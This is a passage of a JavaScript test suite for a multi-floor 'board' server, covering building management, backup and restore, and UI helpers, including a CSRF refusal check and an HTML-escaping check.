// The board's half of the service round (2026-11-24; contracts service.plan
// and board.relay, mirrored in docs/service/): buildings, and a request
// relayed through the desktop app's tunnel. Two real servers: one with no
// relay secret (every Docker board) and one with one (the app's built-in
// board). Every refusal is read off the server's own answer.
//   npm run test:service
import './../src/node-floor.js';
import { spawn } from 'node:child_process';
import { setTimeout as sleep } from 'node:timers/promises';
import { createHmac } from 'node:crypto';
import { readFileSync, writeFileSync, rmSync, mkdtempSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { request as httpRequest } from 'node:http';

// Source read by pattern, with its line endings as committed: a Windows
// checkout (core.autocrlf=true) writes CRLF, and a pattern with \n stops the suite.
const source = (file) => readFileSync(file, 'utf8').replaceAll('\r\n', '\n');

const PORT = Number(process.env.SERVICE_TEST_PORT ?? 8903);
const PORT2 = PORT + 1;
const SECRET = 'a'.repeat(32) + 'b'.repeat(32);
const KEY = 'service-suite-key';
const DBS = [`./data/service-${process.pid}.db`, `./data/service-relay-${process.pid}.db`];

let failures = 0;
const assert = (cond, msg, extra = '') => { console.log(`  ${cond ? '✓' : '✗'} ${msg}${cond || !extra ? '' : `  (${extra})`}`); if (!cond) failures++; };
const eq = (a, b, msg) => {
  const ok = JSON.stringify(a) === JSON.stringify(b);
  assert(ok, ok ? msg : `${msg}\n      got  ${JSON.stringify(a)}\n      want ${JSON.stringify(b)}`);
};
const rmDb = () => { for (const d of DBS) for (const ext of ['', '-wal', '-shm']) rmSync(d + ext, { force: true }); };

function start(port, db, extra = {}) {
  const out = { text: '' };
  const proc = spawn(process.execPath, ['src/server.js'], {
    env: { ...process.env, PORT: String(port), HOST: '127.0.0.1', DB_PATH: db, ORCH_AUTH_TOKEN: KEY, ORCH_AUTH_MODE: 'enforce', ...extra },
    stdio: ['ignore', 'pipe', 'pipe'],
  });
  proc.stdout.on('data', (d) => { out.text += d; });
  proc.stderr.on('data', (d) => { out.text += d; });
  return { proc, out };
}
async function up(port) {
  for (let i = 0; i < 80; i++) { try { if ((await fetch(`http://127.0.0.1:${port}/health`)).ok) return true; } catch { /* not yet */ } await sleep(100); }
  return false;
}

const sign = (payload, secret = SECRET) => {
  const raw = Buffer.from(JSON.stringify(payload), 'utf8').toString('base64url');
  return { 'x-orch-relay': raw, 'x-orch-relay-sig': createHmac('sha256', secret).update(raw, 'utf8').digest('hex') };
};
const ORIGIN = `http://b7k2.localhost:8780`;
const owner = (over = {}) => ({ v: 1, op: 'op_chris', name: 'Chris', role: 'owner', origin: ORIGIN, iat: Date.now(), ...over });

rmDb();
const plain = start(PORT, DBS[0], { ORCH_RELAY_SECRET: '' });
const relayed = start(PORT2, DBS[1], { ORCH_RELAY_SECRET: SECRET });
const A = `http://127.0.0.1:${PORT}`;
const B = `http://127.0.0.1:${PORT2}`;
const post = (base, path, body, headers = {}) => fetch(`${base}${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body: JSON.stringify(body) });
const json = async (r) => ({ status: r.status, body: await r.json().catch(() => null) });
/** A GET with a JSON body, over node:http: fetch sends no body on a GET, and
 *  the service's relay forwards one (QA's F1 on 0.19.10 I1). */
const getWithBody = (url, headers, body) => new Promise((done, fail) => {
  const text = JSON.stringify(body);
  const rq = httpRequest(url, { method: 'GET', headers: { ...headers, 'content-type': 'application/json', 'content-length': Buffer.byteLength(text) } }, (r) => {
    let t = ''; r.on('data', (c) => { t += c; }).on('end', () => { let j = null; try { j = JSON.parse(t); } catch { /* read as null */ } done({ status: r.statusCode, body: j }); });
  });
  rq.on('error', fail); rq.end(text);
});
/**
 * A request that says its body is `size` bytes and sends one: what is refused
 * before its body is read is answered, and what is read first is not (null).
 */
const unsent = (url, headers, size) => new Promise((done) => {
  const rq = httpRequest(url, { method: 'POST', agent: false, headers: { 'content-type': 'application/json', ...headers, 'content-length': size } }, (r) => {
    let t = ''; r.on('data', (c) => { t += c; }).on('end', () => { clearTimeout(late); rq.destroy(); let j = null; try { j = JSON.parse(t); } catch { /* read as null */ } done([r.statusCode, j?.code ?? j?.error ?? null]); });
  });
  const late = setTimeout(() => { rq.destroy(); done(null); }, 1500);
  rq.on('error', () => { /* its end is one of the two above */ });
  rq.write('{');
});
const mcpPost = (base, channel, agent, body) => fetch(`${base}/mcp`, {
  method: 'POST',
  headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': channel, 'x-agent': agent },
  body: JSON.stringify(body),
});
/** Make a floor the way an agent does: an MCP connect and one message. */
async function floor(base, channel) {
  const init = await mcpPost(base, channel, 'dev', { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } });
  const sid = init.headers.get('mcp-session-id');
  await init.text();
  const r = await fetch(`${base}/mcp`, {
    method: 'POST',
    headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': channel, 'x-agent': 'dev', 'mcp-session-id': sid },
    body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'send_message', arguments: { body: `hello from ${channel}` } } }),
  });
  await r.text();
}

try {
  assert(await up(PORT) && await up(PORT2), 'both boards came up');

  console.log('\nbuildings: a board from before has one, and every floor is in it');
  {
    await floor(A, 'alpha');
    await floor(A, 'beta');
    const { body } = await json(await fetch(`${A}/api/buildings`));
    eq(body.buildings.length, 1, 'one building');
    const main = body.buildings[0];
    eq([main.name, main.default, main.floors], ['Headquarters', true, ['alpha', 'beta']], 'it is the default, "Headquarters", and holds every floor');
    assert(/^b_[a-z2-7]{10}$/.test(main.id), `its id is opaque, b_ and ten base32 (${main.id})`);
    const st = await (await fetch(`${A}/api/state`)).json();
    const fl = await (await fetch(`${A}/api/floor`)).json();
    eq([st.buildings.length, fl.buildings.length], [1, 1], 'both payloads list it');
    eq([...st.channels.map((c) => c.building), ...fl.channels.map((c) => c.building)], Array(4).fill(main.id), 'every floor on both payloads names it');
  }

  console.log('\nbuildings: make, rename, move a floor, and the refusals');
  {
    const made = await json(await post(A, '/api/admin/building/create', { name: '  Lab  ' }));
    eq([made.status, made.body.name], [200, 'Lab'], 'a building is made, its name trimmed');
    const lab = made.body.id;
    eq((await json(await post(A, '/api/admin/building/create', { name: 'lab' }))).body, { error: 'There is already a building called "Lab".', code: 'bad_name' }, 'a name taken in another case is refused, naming the one there');
    eq((await json(await post(A, '/api/admin/building/create', { name: '   ' }))).status, 400, 'an empty name is refused');
    eq((await json(await post(A, '/api/admin/building/create', { name: 'x'.repeat(61) }))).status, 400, 'a name over 60 characters is refused');
    eq((await json(await post(A, '/api/admin/building/create', { name: 'two\nlines' }))).status, 400, 'a name of two lines is refused');
    eq((await json(await post(A, '/api/admin/floor/building', { channel: 'beta', building: lab }))).body, { ok: true, channel: 'beta', building: lab, moved: true }, 'a floor moves to it');
    const { body } = await json(await fetch(`${A}/api/buildings`));
    eq(body.buildings.map((b) => [b.name, b.floors]), [['Headquarters', ['alpha']], ['Lab', ['beta']]], 'each building holds its own floors, the default first');
    const st = await (await fetch(`${A}/api/state`)).json();
    eq(st.channels.find((c) => c.channel === 'beta').building, lab, 'the board payload says where the floor went');
    eq((await json(await post(A, '/api/admin/floor/building', { channel: 'nowhere', building: lab }))).status, 404, 'a floor the board does not have is refused');
    eq((await json(await post(A, '/api/admin/floor/building', { channel: 'alpha', building: 'b_nope' }))).status, 404, 'a building the board does not have is refused');
    const del = await json(await post(A, '/api/admin/building/delete', { id: lab }));
    eq([del.status, del.body.code, del.body.floors], [409, 'building_not_empty', ['beta']], 'a building with a floor is not deleted, and says which');
    const mainId = body.buildings[0].id;
    eq((await json(await post(A, '/api/admin/building/delete', { id: mainId }))).body.code, 'default_building', 'the default building is never deleted');
    eq((await json(await post(A, '/api/admin/building/rename', { id: mainId, name: 'Home' }))).body.name, 'Home', 'the default can be renamed');
    await post(A, '/api/admin/channel/archive', { channel: 'beta' });
    eq((await json(await post(A, '/api/admin/building/delete', { id: lab }))).body.code, 'building_not_empty', 'an archived floor still holds its building');
    await post(A, '/api/admin/floor/building', { channel: 'beta', building: mainId });
    eq((await json(await post(A, '/api/admin/building/delete', { id: lab }))).body, { ok: true, id: lab, deleted: true }, 'an empty building is deleted');
    // The default is a checkmark that moves (costmo, 2026-11-27). Floors in
    // the old default stay where they are: only floors that arrive later
    // land in the new one.
    const garage = (await json(await post(A, '/api/admin/building/create', { name: 'Garage' }))).body.id;
    eq((await json(await post(A, '/api/admin/building/default', { id: garage }))).body, { ok: true, id: garage, name: 'Garage', moved: true }, 'another building can be made the default');
    const after = (await json(await fetch(`${A}/api/buildings`))).body.buildings;
    eq(after.map((b) => [b.name, b.default, b.floors]), [['Garage', true, []], ['Home', false, ['alpha', 'beta']]], 'the new default lists first and empty, and the old one keeps its floors');
    eq((await json(await post(A, '/api/admin/building/delete', { id: mainId }))).body.code, 'building_not_empty', 'the old default is an ordinary building now: refused only for its floors');
    eq((await json(await post(A, '/api/admin/building/delete', { id: garage }))).body.code, 'default_building', 'and the new default is the one that cannot be deleted');
    eq((await json(await post(A, '/api/admin/building/default', { id: 'b_nope' }))).status, 404, 'a building the board does not have cannot be made the default');
    eq((await json(await post(A, '/api/admin/building/default', { id: garage }))).body.moved, false, 'making the default the default changes nothing');
    await post(A, '/api/admin/building/default', { id: mainId });
    eq((await json(await post(A, '/api/admin/building/delete', { id: garage }))).status, 200, 'the default moved back, the empty building goes');
    const acts = (await (await fetch(`${A}/api/activity?limit=200`)).json()).rows.map((r) => r.kind);
    for (const k of ['admin.building.create', 'admin.building.rename', 'admin.building.delete', 'admin.floor.building', 'admin.building.default']) assert(acts.includes(k), `the audit trail has ${k}`);
    const cross = await json(await post(A, '/api/admin/building/create', { name: 'Evil' }, { origin: 'https://evil.example' }));
    eq(cross.status, 403, 'a building is not made from another site (the CSRF lock covers the new routes)');
  }

  console.log('\nbuildings: a backup carries them, and a one-floor restore keeps where the floor is here');
  // Each restore writes a pre-restore snapshot beside the board's database,
  // which is in data/: the path its answer names is removed when the block
  // ends, so a run leaves nothing there (desktop-windows 14539).
  const snapshots = new Set();
  const restoring = async (path, body) => {
    const r = await json(await post(A, path, body));
    if (r.body?.snapshot?.path) snapshots.add(r.body.snapshot.path);
    return r;
  };
  try {
    const lab = (await json(await post(A, '/api/admin/building/create', { name: 'Lab' }))).body.id;
    await post(A, '/api/admin/floor/building', { channel: 'alpha', building: lab });
    const backup = await (await fetch(`${A}/api/admin/backup`)).json();
    assert(Array.isArray(backup.tables.buildings) && backup.tables.buildings.length === 2, 'a backup holds the buildings table');
    const old = JSON.parse(JSON.stringify(backup));
    delete old.tables.buildings;
    for (const r of old.tables.channel_flags) delete r.building_id;
    const restore = await restoring('/api/admin/backup/restore', { confirm: 'RESTORE', backup: old });
    eq(restore.status, 200, 'a backup from before buildings restores');
    const after = (await (await fetch(`${A}/api/buildings`)).json()).buildings;
    eq(after.filter((b) => b.default).length, 1, 'and there is still exactly one default after it');
    eq(after.find((b) => b.default).floors.includes('alpha'), true, 'a floor the file filed nowhere is in the default');
    const emptied = JSON.parse(JSON.stringify(backup));
    emptied.tables.buildings = [];
    eq((await restoring('/api/admin/backup/restore', { confirm: 'RESTORE', backup: emptied })).status, 200, 'a file whose buildings table is empty restores');
    const made = (await (await fetch(`${A}/api/buildings`)).json()).buildings;
    eq([made.length, made[0]?.default, made[0]?.name, made[0]?.floors], [1, true, 'Headquarters', ['alpha', 'beta']], 'and a default is made, holding every floor (their building ids name nothing here)');
    const whole = await restoring('/api/admin/backup/restore', { confirm: 'RESTORE', backup });
    eq(whole.status, 200, 'a backup with buildings restores');
    const back = (await (await fetch(`${A}/api/buildings`)).json()).buildings;
    eq(back.map((b) => [b.id, b.floors]), backup.tables.buildings.map((b) => [b.id, b.id === lab ? ['alpha'] : ['beta']]), 'the file\'s buildings, ids and floors come back as they were');
    // One floor from a file whose building ids are another board's.
    const foreign = JSON.parse(JSON.stringify(backup));
    for (const r of foreign.tables.channel_flags) if (r.channel === 'alpha') r.building_id = 'b_elsewhere0';
    const one = await restoring('/api/admin/backup/restore-floor', { channel: 'alpha', confirm: 'alpha', backup: foreign });
    eq(one.status, 200, 'one floor restores from a file whose building ids are another board\'s');
    const still = (await (await fetch(`${A}/api/buildings`)).json()).buildings;
    eq(still.find((b) => b.id === lab)?.floors, ['alpha'], 'and the floor stays in the building it is in here');
  } finally {
    for (const p of snapshots) rmSync(p, { force: true });
  }

  console.log('\nTake a desk: a new floor is made in the building shown, and an existing one is not moved');
  {
    const src = source('src/floor.js');
    assert(src.includes("if (building && !store.listAllChannels().includes(channel) && store.listBuildings().some((b) => b.id === building))"), 'the take route files only a floor that does not exist yet, in a building that does');
    const app = source('src/ui/app.js');
    assert(app.includes("return fm.channel === '__new__' && b ? { building: b } : {};"), 'the dialog sends the building only for a floor typed new');
  }

  console.log('\nthe page: what it decides about buildings');
  {
    const src = source('src/ui/app.js');
    const a = src.indexOf('/* ---------- buildings: what the page decides ---------- */');
    const b = src.indexOf('/* ---------- end buildings ---------- */');
    const p = src.indexOf('/* ---------- put away: what the pills read ---------- */');
    const q = src.indexOf('/* ---------- put away: the pills ---------- */');
    assert(a > 0 && b > a && p > 0 && q > p, 'both sections are where their markers say');
    const tmp = `./data/buildings-${process.pid}.mjs`;
    const escFn = `const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));\n`;
    writeFileSync(tmp, `${escFn}${src.slice(p, q)}\n${src.slice(a, b)}\nexport { onBoard, putAway, buildingNow, inBuildingNow, buildingPicker, buildingHref };\n`);
    let m;
    try { m = await import(new URL(tmp, `file://${process.cwd()}/`)); } finally { rmSync(tmp, { force: true }); }
    const bs = [{ id: 'b_main', name: 'Headquarters', default: true }, { id: 'b_lab', name: 'Lab', default: false }];
    eq(m.buildingNow(bs, 'b_lab'), 'b_lab', 'the building asked for, when the board has it');
    eq(m.buildingNow(bs, 'b_gone'), 'b_main', 'else the default (a building deleted, or another board\'s address)');
    eq(m.buildingNow(bs, null), 'b_main', 'and the default when nothing is asked');
    eq(m.buildingNow([], 'b_lab'), null, 'nothing before the first payload');
    const chs = [{ channel: 'a', building: 'b_main' }, { channel: 'b', building: 'b_lab' }, { channel: 'c', building: 'b_lab', archived: true }, { channel: 'd' }, { channel: 'e', building: 'b_main', archived: true }];
    eq(m.onBoard(chs, 'b_lab').map((c) => c.channel), ['b', 'd'], 'the building\'s floors are its cards, and a floor filed nowhere is never lost');
    eq(m.putAway(chs, 'b_lab').map((c) => c.channel), ['c'], 'and its pills, not another building\'s');
    eq(m.onBoard(chs, 'b_main').map((c) => c.channel), ['a', 'd'], 'the other building shows its own');
    eq(m.onBoard(chs).map((c) => c.channel), ['a', 'b', 'd'], 'with no building known, every floor, as before buildings');
    // The header's building button (costmo, 2026-12-02, in place of a chip each).
    eq(m.buildingPicker([bs[0]], 'b_main'), null, 'one building draws no button');
    eq(m.buildingPicker([], null), null, 'nor does none');
    const pk = m.buildingPicker(bs, 'b_lab', chs, new Set(['Lab']));
    eq(pk.label, 'Lab', 'the button names the building shown, since nothing else on the page says which one you are in');
    eq(pk.rows.map((r) => [r.id, r.on, r.floors, r.shared]), [['b_main', false, 2, false], ['b_lab', true, 1, true]],
      'a row a building: the one shown marked, its floors counted (archived left out, a floor filed nowhere is the default\'s), and shared when somebody was invited to it');
    eq(m.buildingPicker(bs, 'b_gone', chs).label, 'Headquarters', 'a building the board no longer has reads as the default');
    assert(m.buildingHref('b_main') === '?building=b_main&floor=', 'a building\'s link is it on all floors, so ⌘-click opens it elsewhere');
    // Seen remotely, the page says where the building is (costmo, 2026-11-25).
    assert(m.buildingPicker(bs, 'b_lab', chs, new Set(), 'costmo4.local').title.includes('Lab at costmo4.local'), 'remotely, the button\'s hover says the building and the computer it is on');
    assert(!m.buildingPicker(bs, 'b_lab', chs).title.includes(' at '), 'at the keyboard, no machine is named');
  }

  console.log('\nthe page: a relayed board that is away is polled less (task 397)');
  {
    const src = source('src/ui/app.js');
    const a = src.indexOf('/* ---------- a board that is away: what the page decides ---------- */');
    const b = src.indexOf('/* ---------- end a board that is away ---------- */');
    assert(a > 0 && b > a, 'the section is where its markers say');
    const tmp = `./data/poll-hold-${process.pid}.mjs`;
    writeFileSync(tmp, `${src.slice(a, b)}\nexport { pollHold };\n`);
    let m;
    try { m = await import(new URL(tmp, `file://${process.cwd()}/`)); } finally { rmSync(tmp, { force: true }); }
    eq([0, 1, 2, 3].map((n) => m.pollHold(n, true)), [0, 0, 0, 0], 'the first three polls a relayed board misses are followed at the usual pace: a blip, a restart back in seconds');
    eq([4, 5, 6].map((n) => m.pollHold(n, true)), [5000, 5000, 5000], 'the next three are each held five seconds');
    eq([7, 8, 50, 5000].map((n) => m.pollHold(n, true)), [15000, 15000, 15000, 15000], 'and from then a poll goes every fifteen seconds, however long the board is away');
    eq([1, 4, 7, 50].map((n) => m.pollHold(n, false)), [0, 0, 0, 0], 'a page on the board\'s own machine is never held: a miss there is the board restarting, and it is back within one poll');
    eq([m.pollHold(0, true), m.pollHold(undefined, true), m.pollHold(-1, true)], [0, 0, 0], 'and a poll that answered holds nothing');
  }

  console.log('\nthe page: the boards this operator was invited into (costmo, 2026-11-27)');
  {
    const src = source('src/ui/app.js');
    const a = src.indexOf('/* ---------- guest boards: what the page decides ---------- */');
    const b = src.indexOf('/* ---------- end guest boards ---------- */');
    assert(a > 0 && b > a, 'the section is where its markers say');
    const tmp = `./data/guest-boards-${process.pid}.mjs`;
    const escFn = `const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));\n`;
    writeFileSync(tmp, `${escFn}${src.slice(a, b)}\nexport { guestBoardsList, guestBoardTitle, guestBoardUrl, guestBoardsPopHtml, guestBoardHere };\n`);
    let m;
    try { m = await import(new URL(tmp, `file://${process.cwd()}/`)); } finally { rmSync(tmp, { force: true }); }
    eq(m.guestBoardsList(null), [], 'nothing said is no boards');
    const list = m.guestBoardsList([
      { id: 'brd_a', name: 'Pat\'s Mac', label: '  Design  ', state: 'available' },
      { id: 'brd_b', name: 'Studio', state: 'blocked', why: 'The owner turned sharing off.' },
      { id: 'brd_c', state: 'weird' },
      { id: 'brd_a', name: 'again' },
      { name: 'no id' },
    ]);
    eq(list.map((x) => [x.id, x.label, x.state]), [['brd_a', 'Design', 'available'], ['brd_b', 'Studio', 'blocked'], ['brd_c', 'brd_c', 'unknown']],
      'a label wins over the name, the name over the id; a state the page does not know is unknown; a repeated or missing id is dropped');
    const t = m.guestBoardTitle(list[0]);
    assert(t.startsWith('Design — Available') && t.includes("(Pat's Mac)") && t.includes('new window'), 'the hover says the state in words and the board\'s own name under a label');
    assert(m.guestBoardTitle(list[1]).includes('The owner turned sharing off.'), 'and the app\'s reason when it gives one');
    eq(m.guestBoardUrl('/', 'brd_a'), '/?guest_board=brd_a', 'open is the board id on this page\'s address');
    eq(m.guestBoardUrl('/', 'brd_a', ' Ops & Co '), '/?guest_board=brd_a&label=Ops+%26+Co', 'a label is trimmed and encoded');
    eq(m.guestBoardUrl('/', 'brd_a', ''), '/?guest_board=brd_a&label=', 'an empty label asks for the board\'s own name back');
    // The pills are gone; the header's boards popout lists them (costmo, 2026-12-02).
    const html = m.guestBoardsPopHtml(list);
    for (const [state, glyph] of [['available', '✓'], ['blocked', '!'], ['unknown', '–']]) assert(new RegExp(`hp-gl[^"]*" aria-hidden="true">${glyph}</span>`).test(html), `${state} is a glyph (${glyph}), never a colour alone`);
    assert(m.guestBoardsPopHtml(m.guestBoardsList([{ id: 'x', name: '<img>' }])).includes('&lt;img&gt;'), 'a board\'s name is escaped');
    const ow = m.guestBoardsList([{ id: 'a', name: 'A', owner: 'Dana Ruiz', where: ['E3 Webcasting', 'Studio'] }]);
    eq([ow[0].owner, ow[0].where], ['Dana Ruiz', 'E3 Webcasting, Studio'], 'whose board and which buildings, when the app says them');
    assert(m.guestBoardsPopHtml(ow).includes('Dana Ruiz · E3 Webcasting, Studio'), 'and the row\'s second line says them');
    // The board this window shows is a label, never a button that opens a second copy of it (costmo, 2026-11-28).
    const two = m.guestBoardsList([{ id: 'a', name: 'A', here: true, state: 'available' }, { id: 'b', name: 'B', here: true }, { id: 'c', name: 'C', here: 'yes' }]);
    eq(two.map((x) => x.here), [true, false, false], 'one board at most is here, and only when the app says true');
    eq(m.guestBoardHere(two)?.id, 'a', 'and the page can name it');
    eq(m.guestBoardHere(m.guestBoardsList([{ id: 'a' }])), null, 'none, in the person\'s own window');
    const hh = m.guestBoardsPopHtml(two);
    const hereRow = hh.slice(hh.indexOf('data-guest-board="a"'), hh.indexOf('data-guest-board="b"'));
    assert(hereRow.includes('aria-current="page"') && !hereRow.includes('data-gb="open"') && hereRow.includes('>here</span>'), 'the board here is a label reading HERE: nothing that opens');
    assert(hh.slice(hh.indexOf('data-guest-board="b"')).includes('data-gb="open"'), 'the others still open');
    assert(m.guestBoardTitle(two[0]).includes('You are on this board'), 'its hover says so');
    // 0.17.6: the person's own board on another computer (`mine: true`), opened as its owner.
    const mine = m.guestBoardsList([{ id: 'own1', name: 'Studio Mac', state: 'available', mine: true }, { id: 'own2', name: 'Old PC', state: 'unknown', mine: true }, { id: 'g', name: 'Pat', state: 'available' }]);
    eq(mine.map((b) => [b.id, b.mine]), [['own1', true], ['own2', true], ['g', false]], 'mine is carried, and only true counts');
    const mh = m.guestBoardsPopHtml(mine);
    assert(mh.startsWith('<h3>Boards</h3>'), 'the popout\'s title is "Boards" when it holds his own boards too (site-designer)', mh.slice(0, 80));
    const now = Date.parse('2026-12-03T22:00:00Z');
    const yh = m.guestBoardsPopHtml(m.guestBoardsList([{ id: 'on', name: 'Mac', state: 'available', owner: 'Chris', mine: true }, { id: 'off', name: 'PC', state: 'unknown', owner: 'Chris', mine: true, last_seen: '2026-12-03T20:00:00Z' }, { id: 'off2', name: 'Old', state: 'unknown', mine: true }]), now);
    assert(/data-guest-board="on"[\s\S]*?<span class="hp-sub">Yours<\/span>/.test(yh) && !/hp-sub">Chris/.test(yh), 'his own board reads "Yours", not his own name', yh);
    assert(yh.includes('Yours · offline · last seen 2 hours ago') && yh.includes('Last seen ') && yh.includes('Yours · offline</span>'), 'offline: "Yours · offline · last seen 2 hours ago", the time in the hover, and no age when the app gives none');
    const own1 = mh.slice(mh.indexOf('data-guest-board="own1"'), mh.indexOf('data-guest-board="own2"'));
    const own2 = mh.slice(mh.indexOf('data-guest-board="own2"'), mh.indexOf('data-guest-board="g"'));
    assert(own1.includes('data-gb="open"'), 'his own board online opens like any row');
    assert(!own2.includes('data-gb="open"') && own2.includes('aria-disabled="true"'), 'and one offline is muted and opens nothing (site-designer)');
    assert(m.guestBoardsPopHtml(m.guestBoardsList([{ id: 'g', name: 'Pat' }])).startsWith('<h3>Boards shared with you</h3>'), 'with none of his own the title is as before');
  }

  console.log('\nthe page: the header, one row (costmo, 2026-12-02; site-designer\'s sheets)');
  {
    const src = source('src/ui/app.js');
    const a = src.indexOf('/* ---------- header: what the page decides ---------- */');
    const b = src.indexOf('/* ---------- end header ---------- */');
    assert(a > 0 && b > a, 'the section is where its markers say');
    const tmp = `./data/header-${process.pid}.mjs`;
    const escFn = `const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));\n`;
    writeFileSync(tmp, `${escFn}${src.slice(a, b)}\nexport { sharingFrom, headerPeople, headerPhones, headerIcons, headerIconHtml, peoplePopHtml, phonesPopHtml, aboutPopHtml, keepWalk, seenAgo, PHONE_ACTIVE_MS };\n`);
    let m;
    try { m = await import(new URL(tmp, `file://${process.cwd()}/`)); } finally { rmSync(tmp, { force: true }); }
    const html = source('src/ui/index.html');
    for (const gone of ['id="version"', 'id="server-meta"', 'id="building-pick"', 'id="guest-boards"']) assert(!html.includes(gone), `the bar no longer carries ${gone} (version, port and db are ⓘ's; buildings and boards are icons)`);
    for (const sym of ['hdr-info', 'hdr-refresh', 'hdr-settings', 'hdr-buildings', 'hdr-people', 'hdr-boards', 'hdr-phone']) assert(html.includes(`<symbol id="${sym}"`), `the glyph ${sym} is in the page`);
    assert(/id="refresh-now" class="ib"/.test(html) && /id="open-settings" class="ib"/.test(html), '↻ and ⚙ are plain icons, no box');

    eq(m.sharingFrom(null), null, 'a browser has no word from the app: no people, no phones');
    const sh = m.sharingFrom({ on: true, tunnel: 'up', people: [
      { id: 'c1', op: 'op_dana', name: 'Dana Ruiz', where: ['E3 Webcasting'], joined: 'Dana Ruiz' },
      { id: 'c2', op: 'op_lee', name: 'Lee Park', where: 'E3 Webcasting', joined: 'Lee Park' },
      { id: 'c3', op: 'op_sam', name: 'Sam Lee', where: 'Home lab', joined: 'Sam Lee', disconnected_at: '2026-12-03T01:40:00Z' },
      { id: 'c4', op: null, email: 'waiting@example.com', joined: null },
      { id: 'c5', op: 'op_off', name: 'Off Line', joined: 'Off Line' },
    ], phones: [{ id: 'p1', name: 'iPhone', last_seen_at: new Date(Date.now() - 5000).toISOString() }, { id: 'p2', name: 'iPad', last_seen_at: new Date(Date.now() - 7_200_000).toISOString() }] });
    const guests = [
      { op: 'op_dana', name: 'Dana Ruiz', state: 'connected', since: '2026-12-03T02:02:00Z' },
      { op: 'op_lee', name: 'Lee Park', state: 'reconnecting', since: null },
      { op: 'op_x', name: 'Unnamed by the app', state: 'connected', since: null },
    ];
    const pe = m.headerPeople(sh, guests);
    eq(pe.rows.map((r) => [r.name, r.state, r.id]), [['Dana Ruiz', 'connected', 'c1'], ['Lee Park', 'reconnecting', 'c2'], ['Sam Lee', 'disconnected', 'c3'], ['Unnamed by the app', 'connected', null]],
      'connected and reconnecting as the board hears them, a disconnected guest kept (Reconnect from the header), a waiting invitation and somebody not heard from left out, and somebody the app does not name yet still listed');
    eq([pe.tone, pe.badge], ['amber', '!'], 'anyone reconnecting: amber with "!", never colour alone');
    eq([m.headerPeople(sh, guests.slice(0, 1)).tone, m.headerPeople(sh, guests.slice(0, 1)).badge], ['green', null], 'one connected: green, no count');
    eq(m.headerPeople(sh, [guests[0], guests[2]]).badge, '2', 'two or more connected: the count');
    eq([m.headerPeople(sh, []).tone, m.headerPeople(sh, []).badge], ['', null], 'nobody: grey, the button still there while sharing is on');
    eq(m.headerPeople({ ...sh, on: false }, guests), null, 'sharing off: no button');
    const waiting = m.headerPeople(m.sharingFrom({ on: true, people: [{ id: 'c9', op: 'op_w', email: 'w@example.com', joined: null }] }), [{ op: 'op_w', name: 'W', state: 'connected', since: null }]);
    assert(!waiting.rows.some((r) => r.id === 'c9'), 'an invitation still waiting is never a row with buttons, even when the board hears from that person', JSON.stringify(waiting.rows));
    const ph = m.peoplePopHtml(pe);
    assert(/data-hp="disconnect" data-id="c1"/.test(ph) && /data-hp="revoke" data-id="c1"/.test(ph) && /data-hp="reconnect" data-id="c3"/.test(ph) && !/data-hp="disconnect" data-id="c3"/.test(ph), 'Disconnect and Revoke on a connected row, Reconnect and Revoke on a disconnected one');
    assert(ph.includes('E3 Webcasting · reconnecting') && ph.includes('Home lab · disconnected at '), 'each row says its building and its state in words');
    assert(!ph.slice(ph.indexOf('Unnamed by the app')).includes('data-hp="revoke"'), 'a guest the app has not named has nothing to press');

    const pp = m.headerPhones(sh);
    eq([pp.rows.map((r) => r.active), pp.tone, pp.badge], [[true, false], 'green', null], 'a phone seen in the last 30 s is active, and the icon is green');
    eq([m.headerPhones({ ...sh, tunnel: 'retrying' }).tone, m.headerPhones({ ...sh, tunnel: 'retrying' }).badge], ['amber', '!'], 'this computer cut off from the service: amber with "!"');
    eq(m.headerPhones({ ...sh, phones: [] }), null, 'no phone paired: no button');
    assert(m.phonesPopHtml(pp).includes('Active now') && m.phonesPopHtml(pp).includes('Used 2 hours ago'), 'the popout says Active now, or when each was last used');
    {
      // One vocabulary with the desktop app's Settings (0.17.13, item 9;
      // site-designer 9187): the same last_seen_at and now give the same
      // words at every boundary. Settings' own row is lastUsedInWords in the
      // desktop repo's src/main/devices.ts, with these same instants.
      const now = Date.parse('2026-12-08T12:00:00Z');
      const at = (s) => m.seenAgo(new Date(now - s * 1000).toISOString(), now);
      eq([0, 89, 90, 91, 3599, 3600, 86340, 86400 - 1].map(at),
        ['Active now', 'Active now', 'Active now', 'Used 1 minute ago', 'Used 59 minutes ago', 'Used 1 hour ago', 'Used 23 hours ago', 'Used 23 hours ago'],
        'Active now to 90 s inclusive, then minutes and hours floored, singular at one');
      const day = new Date(now - 86_400_000).toLocaleDateString('en-US', { year: 'numeric', month: 'long', day: 'numeric' });
      eq(at(86400), `Last used ${day}`, 'from a day on, the date in this computer\'s own time zone');
      eq([m.seenAgo(null, now), m.seenAgo('not a time', now)], ['Not used yet', 'Not used yet'], 'never seen: Not used yet');
      const one = m.headerPhones(m.sharingFrom({ on: true, tunnel: 'up', phones: [{ id: 'p', name: 'iPhone', last_seen_at: new Date(Date.now() - 91_000).toISOString() }] }));
      assert(m.phonesPopHtml(one).includes('Used 1 minute ago') && !one.rows[0].active, 'the popout and the icon agree just past 90 s: grey, and Used 1 minute ago');
    }
    {
      // The flicker (0.17.12): the app reads /v1/devices every 30 s, so an
      // open phone reads up to ~34 s old just before a read. Active is three
      // reads (costmo: "allow 2 or 3 dropped cycles").
      const aged = (ms) => m.headerPhones(m.sharingFrom({ on: true, tunnel: 'up', phones: [{ id: 'p', name: 'iPhone', last_seen_at: new Date(Date.now() - ms).toISOString() }] }));
